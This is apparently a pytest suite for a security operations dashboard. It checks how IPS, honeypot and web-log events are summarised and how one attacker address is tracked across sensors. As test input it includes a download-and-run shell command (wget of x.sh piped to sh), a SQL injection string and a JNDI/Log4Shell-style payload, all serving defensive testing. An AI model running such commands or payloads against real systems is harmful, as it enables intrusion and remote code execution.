"""An event in words, and one address across all sensors."""
from __future__ import annotations

import time

import pytest

from soc_core.dashboard.summary import describe
from soc_core.mappers import cowrie, honeypot, ips, labctl

BLOCK = ("[2026-07-03 12:00:04.118] [{kind}] Signature match | SRC_IP: 198.51.100.23 | "
         "ATTACK: SQL Injection (Union Based) | PORT: 80 | RESPONSE_TIME: 0.84ms")


def facts(event, record=None):
    summary = describe(event, record)
    named = {f["label"]: f["value"] for f in summary["facts"]}
    assert len(named) == len(summary["facts"]), "the UI keys the facts by label"
    assert all(isinstance(value, str) for value in named.values())
    return summary["headline"], named


def _cowrie(eventid, **fields):
    return cowrie.map_record({
        "eventid": eventid, "timestamp": "2026-12-01T10:00:00.000000Z", "session": "s1",
        "src_ip": "203.0.113.5", "dst_port": 22, "protocol": "ssh", **fields})


@pytest.mark.parametrize("kind,did", [
    # The ALERT line is written first, whatever the IPS does next.
    ("ALERT", "Reported it. Last blocked this address"), ("BLOCK", "Blocked the address")])
def test_an_ips_event_names_its_rule_and_what_the_ips_did(kind, did):
    headline, named = facts(ips.map_line(BLOCK.format(kind=kind)),
                            {"events": 2, "last_block_ms": 5, "last_decision_ms": 5})
    assert headline == named["Rule"] == "SQL Injection (Union Based)"
    assert named["IPS"] == did
    assert named["From"].startswith("Documentation")
    assert named["To"] == "port 80"
    assert named["Technique"].startswith("T1190")
    assert named["Message"] == "Signature match"


def test_an_alert_that_was_blocked_shows_the_block_line():
    block = ips.map_line(BLOCK.format(kind="BLOCK"))
    summary = describe(ips.map_line(BLOCK.format(kind="ALERT")), {"events": 2}, block)
    named = {f["label"]: f for f in summary["facts"]}
    assert named["IPS"]["value"] == "Reported it, then blocked the address"
    assert named["IPS"]["time_ms"] == block["time"]
    assert named["Block log line"]["value"] == block["raw_data"]


def _pushed(**fields):
    from soc_core.ingest import protocol, receiver

    return receiver.message_to_event({
        "v": protocol.PROTOCOL_VERSION, "kind": protocol.KIND_IPS_DETECTION,
        "time_ms": 1796000000000, "src_ip": "198.51.100.23", "dst_port": 80,
        "rule": {"name": "SQL Injection (Union Based)", "pattern": "union"},
        "payload": "x", "blocked": True, "also_matched": ["XSS", "Webshell"], **fields})


def test_a_pushed_block_is_only_a_decision():
    """It is sent before the firewall answers, and the block can fail."""
    _, named = facts(_pushed())
    assert named["IPS"].startswith("Decided to block")
    assert named["Rule"] == "SQL Injection (Union Based), XSS, Webshell"


@pytest.mark.parametrize("accepted,said", [
    ("success", "Let in by the honeypot"), ("failed", "Refused")])
def test_a_honeypot_login(accepted, said):
    headline, named = facts(_cowrie(
        f"cowrie.login.{accepted}", username="root", password="hunter2"))
    assert headline == "Tried to log in over SSH"
    assert (named["Username"], named["Login"]) == ("root", said)
    assert named["Rule"].startswith("None")
    assert "hunter2" not in str(named)


def test_only_a_command_that_matched_a_rule_names_one():
    headline, plain = facts(_cowrie("cowrie.command.input", input="uname -a"))
    assert (headline, plain["Command"]) == ("Ran a command over SSH", "uname -a")
    assert plain["Rule"].startswith("None")

    event = _cowrie("cowrie.command.input", input="cd /tmp; wget http://192.0.2.1/x.sh; sh x.sh")
    _, fetched = facts(event)
    assert fetched["Rule"] == event["finding_info"]["analytic"]["name"]


def test_a_download_shows_its_address_and_hash():
    _, named = facts(_cowrie("cowrie.session.file_download",
                             url="http://192.0.2.1/x.sh", shasum="ab" * 32))
    assert named["File"] == "http://192.0.2.1/x.sh"
    assert named["SHA-256"] == "ab" * 32
    assert "Payload" not in named, "it is the same URL"


def test_web_requests_with_and_without_an_attack():
    line = '198.51.100.23 - - [03/Jul/2026:12:00:04 +0000] "GET {} HTTP/1.1" 500 244 "-" "curl/8"'
    headline, attack = facts(labctl.map_line(line.format("/?q=1'%20OR%201=1--")))
    assert headline == "Web request"
    assert attack["Attack type"] == "SQL Injection"
    assert (attack["Answered"], attack["User agent"]) == ("500", "curl/8")
    _, plain = facts(labctl.map_line(line.format("/about")))
    assert plain["Attack type"] == "None recognised"
    assert "SQL Injection" in attack["Rule"]
    assert plain["Rule"] == "None matched"


@pytest.mark.parametrize("path,rule", [
    ("/?x=${jndi:ldap://h/a}", "One for Public Application Exploitation"),
    ("/", "None recorded")])
def test_a_web_request_to_the_honeypot_is_matched_against_rules(path, rule):
    _, named = facts(honeypot.map_record({
        "service": "http", "src_ip": "203.0.113.5", "src_port": 1, "dst_port": 8080,
        "time_ms": 1796000000000, "duration_ms": 1, "bytes_received": 4,
        "payload": "", "credentials": [], "detail": {"method": "GET", "path": path}}))
    assert named["Rule"].startswith(rule)
    assert named["To"] == "honeypot, port 8080"


def test_a_probe_of_the_simple_honeypot():
    headline, named = facts(honeypot.map_record({
        "service": "smb", "src_ip": "203.0.113.5", "src_port": 1, "dst_port": 445,
        "time_ms": 1796000000000, "duration_ms": 1, "bytes_received": 4,
        "payload": "SMB", "credentials": [], "detail": {"phase": "negotiate"}}))
    assert headline == "SMB probe"
    assert (named["To"], named["Payload"]) == ("port 445", "SMB")


@pytest.mark.parametrize("record,said", [
    (None, "Never reported this address"),
    ({"events": 0, "last_block_ms": None, "last_decision_ms": None},
     "Never reported this address"),
    ({"events": 3, "last_block_ms": None, "last_decision_ms": None},
     "No block of this address recorded"),
    ({"events": 3, "last_block_ms": None, "last_decision_ms": 5},
     "Last decided to block this address"),
    ({"events": 3, "last_block_ms": 5, "last_decision_ms": 7}, "Last blocked this address"),
])
def test_another_sensors_event_says_what_the_ips_knows(record, said):
    event = _cowrie("cowrie.login.failed", username="root")
    assert facts(event, record)[1]["IPS"] == said


def test_an_event_with_nearly_nothing_in_it():
    assert facts({"class_name": "Detection Finding"})[0] == "Detection Finding"


# --------------------------------------------------------------------------
# One address
# --------------------------------------------------------------------------

@pytest.fixture
def client(tmp_path, monkeypatch):
    import soc_core.dashboard.app as app_module
    from soc_core.store import EventStore

    db = str(tmp_path / "source.db")
    now_ms = int(time.time() * 1000)
    old = [ips.map_line(BLOCK.format(kind=kind)) for kind in ("BLOCK", "ALERT")]
    old.append(ips.map_line(BLOCK.format(kind="BLOCK").replace("12:00:04", "12:03:04")))
    old.append(_pushed(time_ms=old[-1]["time"] + 60_000))
    # High without being an alert must not count as a high alert.
    old[-1].update(is_alert=False)
    new = [_cowrie("cowrie.login.failed", username=f"u{n}", timestamp=f"2026-12-01T10:00:0{n}Z")
           for n in range(3)]
    for n, event in enumerate(new):
        event["time"] = now_ms - 60_000 - n
        event["src_endpoint"]["ip"] = "198.51.100.23"
    other = _cowrie("cowrie.login.failed", username="else")
    with EventStore(db) as store:
        store.insert_many(old + new + [other])
    monkeypatch.setattr(app_module, "DB_PATH", db)
    yield app_module.app.test_client()
    app_module._THREAD_STATE.store.close()
    del app_module._THREAD_STATE.store


def test_one_address_across_the_sensors(client):
    page = client.get("/api/source?src_ip=198.51.100.23").get_json()
    sensors = {s["sensor"]: s for s in page["sensors"]}
    assert {name: (s["events"], s["blocked"]) for name, s in sensors.items()} == {
        "honeypot": (3, 0), "ips": (4, 2)}
    for sensor in sensors.values():
        for key in ("events", "alerts", "high", "blocked"):
            assert sum(b[key] for b in sensor["timeline"]) == sensor[key]
        assert all(b["bucket_ms"] % (page["bucket_seconds"] * 1000) == 0
                   for b in sensor["timeline"])
    assert sum(s["events"] for s in sensors.values()) == page["stats"]["total_events"] == 7
    assert sum(s["high"] for s in sensors.values()) == page["stats"]["alert_counts"]["high"]
    assert page["place"].startswith("Documentation")


def test_the_time_range_keeps_first_seen_and_the_last_block(client):
    whole = client.get("/api/source?src_ip=198.51.100.23").get_json()
    hour = client.get("/api/source?src_ip=198.51.100.23&window=60").get_json()
    assert [s["sensor"] for s in hour["sensors"]] == ["honeypot"]
    assert hour["stats"]["total_events"] == 3
    for key in ("first_ms", "last_ms", "ips"):
        assert hour[key] == whole[key]
    first = hour["first_ms"]
    assert hour["ips"] == {"events": 4, "last_block_ms": first + 180_000,
                           "last_decision_ms": first + 240_000}
    assert hour["bucket_seconds"] < whole["bucket_seconds"]


def test_an_address_nobody_saw_and_no_address(client):
    page = client.get("/api/source?src_ip=192.0.2.200").get_json()
    assert (page["sensors"], page["first_ms"], page["last_ms"]) == ([], None, None)
    assert page["ips"] == {"events": 0, "last_block_ms": None, "last_decision_ms": None}
    assert client.get("/api/source").status_code == 400


def test_an_event_comes_with_its_summary_only_when_asked(client):
    row = client.get("/api/events?src_ip=198.51.100.23&source=honeypot").get_json()[0]
    raw = client.get(f"/api/event/{row['uid']}").get_json()
    both = client.get(f"/api/event/{row['uid']}?summary=1").get_json()
    assert both["event"] == raw and "summary" not in raw
    where = next(f for f in both["summary"]["facts"] if f["label"] == "From")
    assert where["address"] == "198.51.100.23"
    last = next(f for f in both["summary"]["facts"] if f["label"] == "IPS")
    assert last["value"] == "Last blocked this address" and last["time_ms"]
